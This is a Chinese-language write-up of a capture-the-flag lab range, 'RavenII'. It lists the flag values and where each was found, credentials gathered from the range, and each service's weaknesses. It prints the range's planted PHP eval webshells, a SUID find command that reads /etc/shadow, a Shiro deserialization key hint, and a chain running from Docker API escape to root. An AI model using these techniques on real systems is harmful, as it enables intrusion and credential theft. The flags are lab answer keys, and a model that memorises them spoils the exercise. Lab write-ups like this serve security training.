# RavenII 案例速查 (2026-08-04 实战)

靶场: <IP> (RavenII, 20+ 服务, 能源电力行业模拟)。4/4 flag 全收。

## Flag 位置

| Flag | 值 | 获取方式 |
|:---|:---|:---|
| flag1 | flag1{a2c1f66d2b8051bd3a5874b5b6e43e21} | /var/www/html/vendor/PATH 隐藏文件 (PATH 环境变量文件藏 flag) |
| flag2 | flag2{6a8ed560f0b5358ecf844108048eb337} | /var/www/flag2.txt |
| flag3 | flag3{a0f568aa9de277887f37730d71520d9b} | WordPress 附件 flag3.png (OCR) |
| flag4 | flag4{df2bc5e951d91581467bb9a2a8ff4425} | /root/flag4.txt (Docker 逃逸) |
| 变体 | flag4{715dea6c055b9fe3337544932f2941ce} | MySQL ibdata1 (wp_posts 内容) |

## 关键凭据

| 系统 | 凭据 |
|:---|:---|
| MySQL (宿主机) | root / <REDACTED> (来自 wp-config.php) |
| 8001 星火 | 任意8位工号 / 123456 (静态), token=<REDACTED> |
| 8002 天盾 | JWT secret: <REDACTED> (javap 提取) |
| 8003 暖通 | 内部token: <REDACTED> (SQLite app.db) |
| 8004 决策 | admin / <REDACTED> (config.js) |
| 8094 攻略页 | MySQL3307 root/root, RabbitMQ guest/guest, VNC vnc12345, FTP匿名 |

## 业务系统攻击面 (攻略页 8094 原文摘要)

- 8001 星火: 工号枚举·静态密码·文件上传 (上传到容器 /tmp/uploads/, 无类型校验)
- 8002 天盾: Swagger泄露·JWT硬编码·未授权创建管理员 (/api/admin/add 带 token 即可)
- 8003 暖通: 全API无鉴权·2000客户遍历·短信轰炸 (验证码固定 123456)
- 8004 决策: config.js 泄露全套凭据 (前端校验登录)
- 8005 极光/8006 北斗: JWT 凭证复用链
- 8010 数据中台: Druid 未授权
- 8007 巡检: patrol/credentials.json = 15套内网密码本
- 8092 Shiro: heapdump 下载 + Key 提取 + 反序列化 RCE (提示 key: kPH+bIxk5D2deZiIxcaaaA==)

## 靶场后门 (自带 webshell)

- /xiao.php: `<?php eval($_REQUEST[1]);?>` → ?1=system('id')
- /shell.php: eval($_POST['pass'])
- /2.php: 冰蝎 (AES key e45e329feb5d925b)
- SUID: /usr/bin/find (root) → find /etc/shadow -exec cat {} \;

## 攻击链复盘

```
A线 fscan → 2375/6379/21/8001-8094
  → Docker 2375 逃逸 → 宿主机 root
  → flag2/flag4 + MySQL 数据 + wp-config 凭据
  → webshell (xiao.php) → www-data → SUID find 提权
  → flag1 + 15套密码本 + 全部业务源码
  → jar 反编译 → 8001/8002 硬编码密钥 → API 认证绕过
  → WordPress 附件 flag3.png → OCR → flag3
```

## 教训

1. fscan 漏高端口 (91xx/92xx docker-proxy 全漏) — 用户主机 netstat 补全
2. 业务系统 flag 常不在 API 响应里, 在容器文件/数据库/图片附件里
3. 靶场概要页 (8094) 是官方攻略, 第一优先读
4. MySQL 密码藏 wp-config.php; 数据文件 (ibdata1) 直接 strings 能搜出 flag
